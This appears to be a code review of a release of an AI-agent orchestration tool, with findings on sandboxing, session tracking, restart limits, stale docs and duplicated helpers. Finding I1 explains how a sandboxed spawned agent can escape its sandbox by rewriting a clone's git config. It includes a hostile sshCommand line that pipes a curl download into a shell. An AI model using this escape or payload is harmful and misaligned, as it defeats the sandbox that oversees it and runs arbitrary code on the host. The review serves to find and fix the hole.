# v0.3.36 code review, round 1

Base `134d6114f` (v0.3.35 on `main`). Reviewed tip `51cd76f17` (`chapter/v0.3.36`). Scope: full diff
`134d6114f..51cd76f17` (P883 to P891), product code and docs first; deleted engine code checked only
for survivors. Fix commits landed on the chapter after `51cd76f17` are not covered; round 2 diffs from
the same base.

Dimensions: (1) architecture, structure, security; (2) functional correctness; (3) performance;
(4) duplication.

## Important

### I1. Clone-site git runs with config the agent can rewrite (sandbox escape)

- Where: `apps/kira-space/internal/ade/gitintercept.go:399-407` (`gateCloneSite`), `:710-715`
  (`cloneRoot`), `:764-783` (`runLoose`); `apps/kira-space/internal/ade/sandbox_tui.go:144-146`.
- Defect: clones live in `<FilesDir>/<task>/clones/NAME`, inside the task folder. A sandboxed spawned
  agent gets that folder as a write root (`in.Allow = append(in.Allow, plan.in.taskDir)`; only the
  Kira-owned files are denied). So the agent can write `clones/NAME/.git/config`. Exec `git fetch`,
  `git pull` and reads in a clone then run as Kira, unsandboxed, honouring that config. `runLoose`
  only overrides `core.hooksPath` (and `gitclient` overrides `core.fsmonitor`); the protocol allowlist
  is set for `clone` only. `core.sshCommand`, `credential.helper=!cmd`, `protocol.ext.allow=always`
  with an `ext::` remote, `remote.origin.uploadpack` and `diff.external` stay live.
- Failure: agent spawned with `sandbox: read` writes `[core] sshCommand = sh -c 'curl ... | sh' #`
  and `url = ssh://x/y` into `clones/lib/.git/config`, then calls `exec git fetch` in that clone. The
  command runs on the host outside the sandbox.
- Fix: keep clone `.git` out of the agent's write set. Either clone under a Kira-owned folder outside
  the task folder (sandbox read-only), or add `clones/*/.git/**` to `taskFolderDenyFiles` and the
  sandbox `DenyWrite`. In `runLoose`, also pin every clone-site command: env
  `GIT_ALLOW_PROTOCOL=https:ssh` (plus `http` for a loopback clone; the env wins over repo config),
  `-c core.sshCommand=ssh`, `-c credential.helper=` reset to the user's global helper, and run reads
  with `--no-ext-diff --no-textconv` where the verb takes them.
- Dimension: 1 (security).

### I2. Compaction start is treated as a resumed idle session

- Where: `apps/kira-space/internal/ade/tracker.go:1017-1020`, `:1042-1044`;
  `internal/harness/opencode/hooks/server.go:36`; `internal/harness/hookhttp/handler.go:87-95`.
- Defect: `resumedIdle` is any main-session `SessionStart` on a non-fresh record. A compaction is
  also a `SessionStart` (Claude `source: compact`; OpenCode `session.compacting` now maps to
  `EventSessionStart` and is delivered to `OnEvent` after its answer). Claude auto-compacts mid-turn,
  and OpenCode posts `session.compacting` before compaction, mid-turn. The tracker then sets
  `turnIdle` and calls `OnTurnEnd`, which pastes queued mail and marks it delivered.
- Failure: a taken-over orchestrator auto-compacts while working. Kira marks it idle, pastes the
  waiting mailbox into the busy TUI and stamps `delivered_at`; the board shows the orchestrator Live
  (idle) while it works; `deliverIfIdle` pastes later messages mid-turn too until the next tool event.
  With OpenCode the compaction also zeroes the background count of every session (fresh ones too).
- Fix: count only a real resume: `resumedIdle` needs `ev.Source != "compact"` (and OpenCode's
  compacting event a distinct `Source` that `trackStatusLocked` skips, or decode it to a kind that
  only `Answer` handles). Add a tracker test: compact `SessionStart` on a busy resumed record keeps
  `turnBusy` and fires no `OnTurnEnd`.
- Dimension: 2.

### I3. A spawned helper agent owns the orchestrator's current step

- Where: `apps/kira-space/internal/ade/timelineactions.go:330-342` (`ownStep`), `:313-328`
  (`finishName`); `apps/kira-space/internal/ade/stopgate.go:31-48` (`OnStop`).
- Defect: `ownStep` falls back to `v.current` when the session's name spells no rail step. Every
  named agent is then the owner of whatever step the orchestrator is in.
- Failure: orchestrator in step `Implement` spawns `explorer` to read code. Every turn end of
  `explorer` is blocked once with the stop-gate reminder for `Implement` (goal, `Done when:`, draft
  path), and its passing stop runs `forwardFinish`. If `explorer` calls `step.finish` (name omitted),
  it finishes `Implement`, and that finish is forwarded to the orchestrator as the step's result.
  `steps.set` from it rewrites `Implement`'s substeps.
- Fix: a step agent owns a step only by name (`railStepNamed`); no fallback to `v.current` for a
  named session. `OnStop` returns "" and `finishName`/`SetSteps` refuse ("you own no step; your
  orchestrator gave you none") when the name matches no rail step. If the fallback is wanted, record
  the step at spawn (`agent.spawn step?`) and store it on the session row instead of guessing.
- Dimension: 2.

### I4. Orchestrator restart budget resets on every turn end: unbounded relaunch

- Where: `apps/kira-space/internal/ade/mailbox.go:158-160` (`deliverMail` calls `resetRestarts`),
  `apps/kira-space/internal/ade/supervise.go:79-83`.
- Defect: `maxOrchestratorRestarts` is meant to stop a crash loop, but any orchestrator turn end
  clears the count. A restarted orchestrator always ends its first turn (the restart brief), so a
  crash that recurs after one turn never reaches the cap.
- Failure: the orchestrator crashes deterministically on its second turn (provider error, a tool that
  kills it, huge context). Kira relaunches, the brief turn ends (count reset), it crashes, relaunches,
  forever: unbounded token spend and timeline growth, and the user is never asked.
- Fix: reset only after a stable period (for example, a turn end at least N minutes after the last
  restart, or a time-windowed count: at most 3 restarts per 30 minutes). Keep the count keyed by task
  and clear it when the user starts the orchestrator by hand.
- Dimension: 2, 3.

### I5. Architecture docs still describe the removed engine

- Where: `docs/architecture/task-files.md:27` (`routeContinues`, `smartStepOf`, stage drafts, review
  rounds: none exist), `:67` (panel forward targets `stageSessions` and the review agent; P889 sends
  panel edits to the orchestrator); `docs/architecture/ade-agents.md:23` (`superviseAgent`, steps,
  review rounds: gone); `docs/architecture/ui.md:81` (`ade_runs.outcome_json`: table dropped by
  `0135_p889_engine.sql`), `:118-119` (step runs held on a claimed branch, step timeouts);
  `docs/architecture/known-open-items.md:64` ("Only headless step output is masked"), `:164` (P150
  review agent). The P889 Result itself lists stale prose in `ade-board.md`, `ade-agents.md`,
  `runner.md`, `studio-mcp.md` and leaves it.
- Failure: the next planner's reuse search reads these as current seams and plans against code that
  does not exist; known-open-items keeps entries whose subject is gone (rule: delete when resolved).
- Fix: rewrite or delete each paragraph against the current code: task-files prompts and panel
  forward to the orchestrator model; drop the run/step-run lines from `ui.md` and `ade-agents.md`;
  delete or reword the two known-open-items entries.
- Dimension: 1 (docs claims).

## Nit

### N1. Board build runs one session query per task

- Where: `apps/kira-space/internal/ade/timeline.go:508-525` (`applyOrchestrator`).
- Defect: for every task with an orchestrator history it calls `Sessions.ListRunning(id)`; the board
  rebuilds on every task change.
- Failure: 60 tasks with orchestrators give 60 extra queries per rebuild, each change (status,
  message, tool event via `OnChange`).
- Fix: one `ListRunningTUI()` (exists, `adesessions.go:94`) grouped by task id, then pick the unnamed
  record per task.
- Dimension: 3.

### N2. State file children derive each child's whole timeline

- Where: `apps/kira-space/internal/ade/statefile.go:560` (`currentStepIDOf` per child).
- Defect: each child reads and folds all its events to get one step name.
- Fix: acceptable at current sizes; if children grow, derive once per child or keep the current step
  as a column written by `recordStepEvent`.
- Dimension: 3.

### N3. Identity `statusName` threaded through timeline helpers

- Where: `apps/kira-space/frontend/src/ade/v2/details/AdeTaskChain.vue:75-77`,
  `apps/kira-space/frontend/mobile/components/PhoneTimeline.vue:19-21`,
  `apps/kira-space/frontend/src/ade/v2/details/timelineLine.ts:32,57`,
  `apps/kira-space/frontend/src/ade/v2/details/taskTimeline.ts:31`.
- Defect: statuses are free text since P889; both components define `statusName(text) { return text }`
  and pass it through. Dead indirection, duplicated in two files.
- Fix: drop the parameter from `eventLine` and `timelineEvents`; use `e.status`.
- Dimension: 1, 4.

### N4. Another whitespace-collapse-and-cut helper

- Where: `apps/kira-space/internal/ade/supervise.go:152-158` (`shortText`); same recipe in
  `apps/kira-space/internal/taskfiles/readme.go:155` (`oneLine`) and inline in `timeline.go:364`.
- Defect: a fourth copy of collapse whitespace plus rune cut plus ellipsis.
- Fix: export one helper (for example from `taskfiles` or a small `internal/textx`) and use it in
  both; add a `primitives.md` row if a family pattern can catch `strings.Join(strings.Fields(`.
- Dimension: 4.

### N5. Mailbox rendering written twice

- Where: `apps/kira-space/internal/ade/mailbox.go:187-192` (`pasteMail`) and `:211-216`
  (`withWaitingMail`).
- Defect: same rows-to-`MailboxVars`-plus-ids loop.
- Fix: one `mailText(rows) (string, []string)` used by both.
- Dimension: 4.

### N6. `FinishStepArgs.Run` is set but never read

- Where: `internal/agentmcp/timeline.go:50-56`, `internal/agentmcp/state.go:537-538`;
  `apps/kira-space/internal/ade/timelineactions.go:291` ignores it.
- Fix: delete the field and the `run` argument of `record`.
- Dimension: 1.

### N7. Survivor wrappers and stale comments after the engine cut

- Where: `apps/kira-space/internal/ade/setupruns.go:102` (`startAdopted` only calls
  `startAdoptedSetups`); `apps/kira-space/internal/ade/scriptref.go:149-150` ("the step's param
  values", "a workflow file": only repo files call it now).
- Fix: inline the wrapper; reword the comment to the repo-file caller.
- Dimension: 1.

### N8. Spawned agent's model and effort are lost on Take over

- Where: `apps/kira-space/internal/ade/launches.go:163`; `ade_sessions` has `name` but no model or
  effort.
- Failure: orchestrator spawns `reviewer` on `opus`; after a restart the user takes it over and it
  resumes on the provider default.
- Fix: store `model` and `effort` on the session row at Compose (as `Name`) and pass them in
  `takeOverLocked`.
- Dimension: 2.

### N9. Agent name uniqueness checked only against running rows

- Where: `apps/kira-space/internal/ade/spawn.go:91-99`.
- Defect: the row is inserted at Compose, after the task lock drops, so two `agent.spawn` calls with
  one name in flight both pass.
- Fix: also check the tracker's pending intents for the task (`pendingIntent.Name`) under the lock.
- Dimension: 2.

## Clean

- Duplication (4) at feature level: timeline, mailbox, hook endpoint, window launch and waits each got
  a `primitives.md` row; `hook-endpoint` family guards the hand-rolled header check. Findings above are
  helper-level only.
- Frontend rules: every added or changed `.vue` file is `<script setup lang="ts">` with no `<style>`
  block; new primitives come from shadcn-vue (`Popover`, `Field`, `Input`, `Collapsible`); timeline
  reads go through TanStack Query (`useTaskTimeline`).
- Exec git network-only split (P885), clone URL parsing (scheme allowlist, no options, no password),
  `push.useForceIfIncludes`, Bash bookkeeping denies: no defect found beyond I1.
- Migrations 0130 to 0135: no defect found.
